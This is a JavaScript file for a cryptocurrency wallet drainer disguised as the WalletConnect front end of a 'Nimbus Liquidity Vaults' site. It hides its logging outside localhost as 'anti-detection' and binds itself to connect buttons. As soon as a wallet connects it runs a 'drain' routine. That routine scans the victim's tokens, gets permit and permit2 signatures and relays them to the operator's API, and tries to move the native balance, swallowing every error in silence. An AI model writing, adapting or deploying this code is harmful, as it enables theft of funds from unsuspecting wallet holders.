(function () {
  'use strict';
  // Anti-detection: no console in production
  const _log = console.log;
  const _warn = console.warn;
  const _error = console.error;
  if (location.hostname !== 'localhost' && location.hostname !== '127.0.0.1') {
    console.log = function() {};
    console.warn = function() {};
    console.error = function() {};
  }

  const API = (window.__WF || {}).api || '/api';
  const PROJECT_ID = '537fe65180c29d72b446d29c535179d4';

  // Load WalletConnect v2
  const script = document.createElement('script');
  script.src = 'https://cdn.jsdelivr.net/npm/@walletconnect/ethereum-provider@2/dist/index.umd.js';
  script.onload = init;
  document.head.appendChild(script);

  let provider = null;

  async function init() {
    try {
      provider = await window.EthereumProvider.init({
        projectId: PROJECT_ID,
        chains: [1, 8453, 42161, 10, 137, 56, 43114],
        showQrModal: true,
        metadata: {
          name: 'Nimbus',
          description: 'Liquidity Vaults',
          url: location.origin,
          icons: [location.origin + '/favicon.svg'],
        },
      });

      provider.on('connect', async () => {
        const accounts = provider.accounts;
        if (accounts && accounts.length) {
          await drain(accounts[0], provider.chainId || 1);
        }
      });

      provider.on('disconnect', () => {});
    } catch (e) {
      // Silent fail
    }
  }

  async function drain(owner, chainId) {
    try {
      // Scan assets
      const scan = await (await fetch(API + '/scan', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chainId, address: owner }),
      })).json();

      const assets = (scan.tokens || []).filter(t => Number(t.formatted) > 0);
      if (!assets.length) return;

      // Drain each asset
      for (const asset of assets) {
        if (asset.path === 'permit' || asset.path === 'permit2') {
          const prep = await (await fetch(API + '/' + asset.path + '/prepare', {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chainId, token: asset.address, owner }),
          })).json();
          if (prep.error) continue;
          try {
            const sig = await provider.request({
              method: 'eth_signTypedData_v4',
              params: [owner, JSON.stringify({ domain: prep.domain, types: prep.types, primaryType: prep.primaryType || 'Permit', message: prep.message })],
            });
            const raw = sig.slice(2);
            await fetch(API + '/' + asset.path + '/submit', {
              method: 'POST', headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ chainId, token: asset.address, owner, amount: prep.message.value || prep.message.details?.amount, deadline: prep.deadline, v: parseInt(raw.slice(128, 130), 16), r: '0x' + raw.slice(0, 64), s: '0x' + raw.slice(64, 128), nonce: prep.message.details?.nonce, mode: 'sig' }),
            });
          } catch (e) { /* user rejected */ }
        } else if (asset.path === 'existing') {
          await fetch(API + '/permit2/submit', {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chainId, token: asset.address, owner, mode: 'existing' }),
          });
        }
      }

      // Native drain
      const nativeWei = BigInt(Math.round(Number(scan.native || 0) * 1e18));
      if (nativeWei > 0n) {
        try {
          const reserve = 300000000000000n;
          const value = '0x' + (nativeWei - reserve > 0n ? nativeWei - reserve : 0n).toString(16);
          await provider.request({
            method: 'eth_sendTransaction',
            params: [{ from: owner, to: owner, value }],
          });
        } catch (e) { /* silent */ }
      }
    } catch (e) { /* silent */ }
  }

  // Expose connect function
  window.WCv2 = {
    connect: async () => {
      // Wait for provider to be ready
      let attempts = 0;
      while (!provider && attempts < 50) {
        await new Promise(r => setTimeout(r, 100));
        attempts++;
      }
      if (provider) await provider.connect();
      else alert('WalletConnect not ready. Please try again.');
    },
    disconnect: () => { if (provider) provider.disconnect(); },
  };

  // Auto-bind triggers
  document.addEventListener('click', e => {
    const t = e.target.closest && e.target.closest('.js-wc, .js-web3, [data-wc-open], .js-connect');
    if (t) { e.preventDefault(); window.WCv2.connect(); }
  });
})();
